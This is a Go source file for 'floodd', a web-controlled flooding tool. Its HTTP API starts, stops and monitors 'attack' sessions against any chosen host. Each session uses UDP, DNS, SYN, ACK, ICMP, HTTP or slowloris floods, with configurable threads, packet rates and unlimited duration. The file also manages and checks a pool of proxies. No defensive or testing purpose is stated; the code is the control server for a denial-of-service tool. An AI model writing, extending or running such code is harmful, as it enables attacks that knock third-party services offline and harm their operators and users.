package main

import (
	"context"
	"crypto/subtle"
	"embed"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io/fs"
	"log"
	"net"
	"net/http"
	"net/url"
	"os"
	"strings"
	"sync"
	"time"

	"floodd/internal/engine"
)

//go:embed web/*
var webFS embed.FS

type server struct {
	eng   *engine.Engine
	token []byte

	statePath string
	stateMu   sync.Mutex
}

type persistedState struct {
	Proxies string `json:"proxies"`
}

type attackRequest struct {
	Target      string `json:"target"`
	Port        int    `json:"port"`
	Method      string `json:"method"`
	DurationS   int    `json:"duration_s"`
	Threads     int    `json:"threads"`
	PPS         int    `json:"pps"`
	PayloadSize int    `json:"payload_size"`
	UseTLS      bool   `json:"use_tls"`
	HTTPMethod  string `json:"http_method"`
	Path        string `json:"path"`
	HostHeader  string `json:"host_header"`
	UserAgent   string `json:"user_agent"`
}

func main() {
	listen := flag.String("listen", "127.0.0.1:8080", "HTTP listen address")
	token := flag.String("token", "", "API bearer token (empty disables auth)")
	statePath := flag.String("state", "floodd-state.json", "path to persisted proxy pool (empty disables)")
	flag.Parse()

	host, _, err := net.SplitHostPort(*listen)
	if err != nil {
		log.Fatalf("invalid -listen %q: %v", *listen, err)
	}
	if *token == "" && !isLoopback(host) {
		log.Printf("warning: -token is empty and %s is not a loopback address; the API is unauthenticated", *listen)
	}

	sub, err := fs.Sub(webFS, "web")
	if err != nil {
		log.Fatalf("embed web: %v", err)
	}

	s := &server{eng: engine.New(), token: []byte(*token), statePath: *statePath}
	if s.statePath != "" {
		st, err := loadState(s.statePath)
		if err != nil {
			log.Printf("state: %v", err)
		} else if st.Proxies != "" {
			valid, invalid := s.eng.SetProxies(st.Proxies)
			log.Printf("state: restored %d proxies (%d invalid) from %s", valid, invalid, s.statePath)
		}
	}

	mux := http.NewServeMux()
	mux.HandleFunc("/api/attack", s.auth(s.handleAttack))
	mux.HandleFunc("/api/stop", s.auth(s.handleStop))
	mux.HandleFunc("/api/sessions", s.auth(s.handleSessions))
	mux.HandleFunc("/api/sessions/clear", s.auth(s.handleSessionsClear))
	mux.HandleFunc("/api/stats", s.auth(s.handleStats))
	mux.HandleFunc("/api/health", s.auth(s.handleHealth))
	mux.HandleFunc("/api/proxies", s.auth(s.handleProxies))
	mux.HandleFunc("/api/proxies/check", s.auth(s.handleProxyCheck))
	mux.Handle("/", http.FileServer(http.FS(sub)))

	srv := &http.Server{
		Addr:              *listen,
		Handler:           mux,
		ReadHeaderTimeout: 10 * time.Second,
		IdleTimeout:       90 * time.Second,
	}
	log.Printf("floodd listening on %s", *listen)
	if err := srv.ListenAndServe(); err != nil && !errors.Is(err, http.ErrServerClosed) {
		log.Fatal(err)
	}
}

func isLoopback(host string) bool {
	if host == "" {
		return false
	}
	if strings.EqualFold(host, "localhost") {
		return true
	}
	ip := net.ParseIP(host)
	return ip != nil && ip.IsLoopback()
}

func (s *server) auth(next http.HandlerFunc) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if len(s.token) == 0 {
			next(w, r)
			return
		}
		const prefix = "Bearer "
		h := r.Header.Get("Authorization")
		if !strings.HasPrefix(h, prefix) ||
			subtle.ConstantTimeCompare([]byte(h[len(prefix):]), s.token) != 1 {
			writeJSON(w, http.StatusUnauthorized, map[string]any{"ok": false, "error": "unauthorized"})
			return
		}
		next(w, r)
	}
}

func (s *server) handleHealth(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, http.StatusOK, map[string]bool{"ok": true})
}

func (s *server) handleAttack(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeJSON(w, http.StatusMethodNotAllowed, map[string]any{"ok": false, "error": "POST required"})
		return
	}
	var req attackRequest
	if err := decodeJSON(w, r, &req, 1<<16); err != nil {
		writeJSON(w, http.StatusBadRequest, map[string]any{"ok": false, "error": err.Error()})
		return
	}
	cfg, err := buildConfig(r.Context(), req)
	if err != nil {
		writeJSON(w, http.StatusBadRequest, map[string]any{"ok": false, "error": err.Error()})
		return
	}
	id, err := s.eng.Run(cfg)
	if err != nil {
		status := http.StatusBadRequest
		if errors.Is(err, engine.ErrMaxSessions) {
			status = http.StatusConflict
		}
		writeJSON(w, status, map[string]any{"ok": false, "error": err.Error()})
		return
	}
	log.Printf("session %s started: method=%s target=%s:%d threads=%d duration=%ds pps=%d", id, cfg.Method, cfg.Target, cfg.Port, cfg.Threads, cfg.DurationS, cfg.PPS)
	writeJSON(w, http.StatusOK, map[string]any{"ok": true, "id": id})
}

func (s *server) handleStop(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeJSON(w, http.StatusMethodNotAllowed, map[string]any{"ok": false, "error": "POST required"})
		return
	}
	var body struct {
		ID string `json:"id"`
	}
	if r.ContentLength != 0 {
		if err := decodeJSON(w, r, &body, 4096); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]any{"ok": false, "error": err.Error()})
			return
		}
	}
	id := strings.TrimSpace(body.ID)
	if err := s.eng.Stop(id); err != nil {
		writeJSON(w, http.StatusBadRequest, map[string]any{"ok": false, "error": err.Error()})
		return
	}
	if id == "" {
		log.Printf("all sessions stopped")
	} else {
		log.Printf("session %s stopped", id)
	}
	writeJSON(w, http.StatusOK, map[string]any{"ok": true})
}

func (s *server) handleSessions(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		writeJSON(w, http.StatusMethodNotAllowed, map[string]any{"ok": false, "error": "GET required"})
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"ok":       true,
		"max":      engine.MaxSessions,
		"sessions": s.eng.Sessions(),
	})
}

func (s *server) handleSessionsClear(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeJSON(w, http.StatusMethodNotAllowed, map[string]any{"ok": false, "error": "POST required"})
		return
	}
	var body struct {
		ID string `json:"id"`
	}
	if r.ContentLength != 0 {
		if err := decodeJSON(w, r, &body, 4096); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]any{"ok": false, "error": err.Error()})
			return
		}
	}
	id := strings.TrimSpace(body.ID)
	if id == "" {
		n := s.eng.ForgetStopped()
		log.Printf("cleared %d stopped sessions", n)
		writeJSON(w, http.StatusOK, map[string]any{"ok": true, "cleared": n})
		return
	}
	if !s.eng.Forget(id) {
		writeJSON(w, http.StatusBadRequest, map[string]any{"ok": false, "error": "session not found or still running"})
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"ok": true, "cleared": 1})
}

func (s *server) handleStats(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		writeJSON(w, http.StatusMethodNotAllowed, map[string]any{"ok": false, "error": "GET required"})
		return
	}
	writeJSON(w, http.StatusOK, s.eng.Snapshot())
}

func (s *server) handleProxies(w http.ResponseWriter, r *http.Request) {
	switch r.Method {
	case http.MethodGet:
		writeJSON(w, http.StatusOK, map[string]any{"ok": true, "count": s.eng.ProxyCount()})
	case http.MethodPost:
		var body struct {
			Text string `json:"text"`
		}
		if err := decodeJSON(w, r, &body, 8<<20); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]any{"ok": false, "error": err.Error()})
			return
		}
		valid, invalid := s.eng.SetProxies(body.Text)
		s.saveState()
		log.Printf("proxy pool updated: %d valid, %d invalid", valid, invalid)
		writeJSON(w, http.StatusOK, map[string]any{"ok": true, "count": valid, "invalid": invalid})
	default:
		writeJSON(w, http.StatusMethodNotAllowed, map[string]any{"ok": false, "error": "GET or POST required"})
	}
}

func (s *server) handleProxyCheck(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeJSON(w, http.StatusMethodNotAllowed, map[string]any{"ok": false, "error": "POST required"})
		return
	}
	var body struct {
		Text      string `json:"text"`
		Target    string `json:"target"`
		TimeoutMS int    `json:"timeout_ms"`
	}
	if err := decodeJSON(w, r, &body, 8<<20); err != nil {
		writeJSON(w, http.StatusBadRequest, map[string]any{"ok": false, "error": err.Error()})
		return
	}
	target := strings.TrimSpace(body.Target)
	if target != "" {
		if _, _, err := net.SplitHostPort(target); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]any{"ok": false, "error": "target must be host:port"})
			return
		}
	}
	timeout := 6 * time.Second
	if body.TimeoutMS >= 500 && body.TimeoutMS <= 30000 {
		timeout = time.Duration(body.TimeoutMS) * time.Millisecond
	}
	results, invalid := engine.ProbeProxies(r.Context(), body.Text, target, timeout, 32)
	alive := 0
	for _, res := range results {
		if res.Alive {
			alive++
		}
	}
	log.Printf("proxy check: %d alive, %d dead, %d invalid", alive, len(results)-alive, invalid)
	writeJSON(w, http.StatusOK, map[string]any{
		"ok":      true,
		"alive":   alive,
		"dead":    len(results) - alive,
		"invalid": invalid,
		"results": results,
	})
}

func loadState(path string) (persistedState, error) {
	var st persistedState
	b, err := os.ReadFile(path)
	if err != nil {
		if errors.Is(err, fs.ErrNotExist) {
			return st, nil
		}
		return st, err
	}
	if err := json.Unmarshal(b, &st); err != nil {
		return st, fmt.Errorf("parse %s: %v", path, err)
	}
	return st, nil
}

// saveState writes the proxy pool to disk so a restart does not lose it.
func (s *server) saveState() {
	if s.statePath == "" {
		return
	}
	s.stateMu.Lock()
	defer s.stateMu.Unlock()
	b, err := json.MarshalIndent(persistedState{Proxies: s.eng.ProxyText()}, "", "  ")
	if err != nil {
		log.Printf("state save: %v", err)
		return
	}
	tmp := s.statePath + ".tmp"
	if err := os.WriteFile(tmp, b, 0o600); err != nil {
		log.Printf("state save: %v", err)
		return
	}
	if err := os.Rename(tmp, s.statePath); err != nil {
		log.Printf("state save: %v", err)
	}
}

func decodeJSON(w http.ResponseWriter, r *http.Request, dst any, limit int64) error {
	r.Body = http.MaxBytesReader(w, r.Body, limit)
	dec := json.NewDecoder(r.Body)
	dec.DisallowUnknownFields()
	if err := dec.Decode(dst); err != nil {
		return fmt.Errorf("invalid JSON: %v", err)
	}
	return nil
}

func writeJSON(w http.ResponseWriter, status int, v any) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(status)
	_ = json.NewEncoder(w).Encode(v)
}

func buildConfig(ctx context.Context, req attackRequest) (engine.Config, error) {
	method := strings.ToLower(strings.TrimSpace(req.Method))
	maxThreads := 1000
	known := true
	switch method {
	case "udp", "dns", "syn", "ack", "icmp", "http":
	case "slowloris":
		maxThreads = 10000
	default:
		known = false
	}
	if !known {
		return engine.Config{}, fmt.Errorf("unknown method %q", req.Method)
	}

	target := strings.TrimSpace(req.Target)
	if target == "" {
		return engine.Config{}, fmt.Errorf("target is required")
	}
	ip, err := resolveIPv4(ctx, target)
	if err != nil {
		return engine.Config{}, err
	}

	port := req.Port
	if port == 0 && method == "dns" {
		port = 53
	}
	if port < 1 || port > 65535 {
		return engine.Config{}, fmt.Errorf("port must be 1..65535")
	}
	if req.Threads < 1 || req.Threads > maxThreads {
		return engine.Config{}, fmt.Errorf("threads must be 1..%d for %s", maxThreads, method)
	}
	if req.DurationS < 0 || req.DurationS > 3600 {
		return engine.Config{}, fmt.Errorf("duration_s must be 0 (unlimited) or 1..3600")
	}
	if req.PPS < 0 {
		return engine.Config{}, fmt.Errorf("pps must be >= 0")
	}

	payload := req.PayloadSize
	if method == "udp" {
		if payload == 0 {
			payload = 1024
		}
		if payload < 1 || payload > 65507 {
			return engine.Config{}, fmt.Errorf("payload_size must be 1..65507")
		}
	}

	httpMethod := strings.ToUpper(strings.TrimSpace(req.HTTPMethod))
	if httpMethod == "" {
		httpMethod = http.MethodGet
	}
	path := strings.TrimSpace(req.Path)
	if path == "" {
		path = "/"
	}
	if !strings.HasPrefix(path, "/") {
		path = "/" + path
	}
	if _, err := url.ParseRequestURI(path); err != nil {
		return engine.Config{}, fmt.Errorf("invalid path: %v", err)
	}
	if method == "http" && httpMethod != http.MethodGet && httpMethod != http.MethodPost {
		return engine.Config{}, fmt.Errorf("http_method must be GET or POST")
	}

	return engine.Config{
		Target:      target,
		IP:          ip,
		Port:        port,
		Method:      method,
		DurationS:   req.DurationS,
		Threads:     req.Threads,
		PPS:         req.PPS,
		PayloadSize: payload,
		UseTLS:      req.UseTLS,
		HTTPMethod:  httpMethod,
		Path:        path,
		HostHeader:  strings.TrimSpace(req.HostHeader),
		UserAgent:   strings.TrimSpace(req.UserAgent),
	}, nil
}

func resolveIPv4(ctx context.Context, target string) (string, error) {
	if ip := net.ParseIP(target); ip != nil {
		if ip4 := ip.To4(); ip4 != nil {
			return ip4.String(), nil
		}
		return "", fmt.Errorf("target must be IPv4")
	}
	lookupCtx, cancel := context.WithTimeout(ctx, 5*time.Second)
	defer cancel()
	addrs, err := net.DefaultResolver.LookupHost(lookupCtx, target)
	if err != nil {
		return "", fmt.Errorf("resolve %s: %v", target, err)
	}
	for _, a := range addrs {
		if ip := net.ParseIP(a); ip != nil && ip.To4() != nil {
			return ip.String(), nil
		}
	}
	return "", fmt.Errorf("no IPv4 address for %s", target)
}
